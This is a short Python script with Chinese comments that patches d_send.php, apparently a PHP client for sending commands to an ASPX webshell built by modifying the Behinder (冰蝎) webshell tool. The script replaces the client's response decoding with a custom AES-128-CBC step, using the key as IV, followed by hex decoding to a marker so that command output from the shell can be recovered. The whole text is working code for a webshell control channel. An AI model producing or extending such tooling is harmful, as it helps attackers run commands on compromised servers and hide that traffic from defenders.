# -*- coding: utf-8 -*-
# d_send.php 响应恢复段补丁（r-string 匹配文件字面转义）
import io
p = r"D:\冰蝎二开\work\aspx-connect\d_send.php"
src = io.open(p, encoding="utf-8", newline="").read()
old = r'''$out = base64_decode($resp, true);
if ($out === false) { echo "[RAW] " . var_export($resp, true) . "\n"; exit(0); }
echo "CMD: " . $cmd . "\n---\n" . $out . "\n";'''
new = r'''// 响应恢复：壳 X = Pd7r(hex(输出)+Z+0x00)；客户端 CBC-Enc(X) = hex(输出)+Z+0x00 → hex 解码（到 Z）→ 输出
$t = openssl_encrypt($resp, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $key);
$out = "";
for ($i = 0; $i < strlen($t); $i += 2) {
    $pair = substr($t, $i, 2);
    if (strpos($pair, "Z") !== false || !ctype_xdigit($pair)) { break; }
    $out .= chr(hexdec($pair));
}
echo "CMD: " . $cmd . "\n---\n" . $out . "\n";'''
assert old in src, "resp block not found"
src = src.replace(old, new)
io.open(p, "w", encoding="utf-8", newline="").write(src)
print("d_send recover OK")
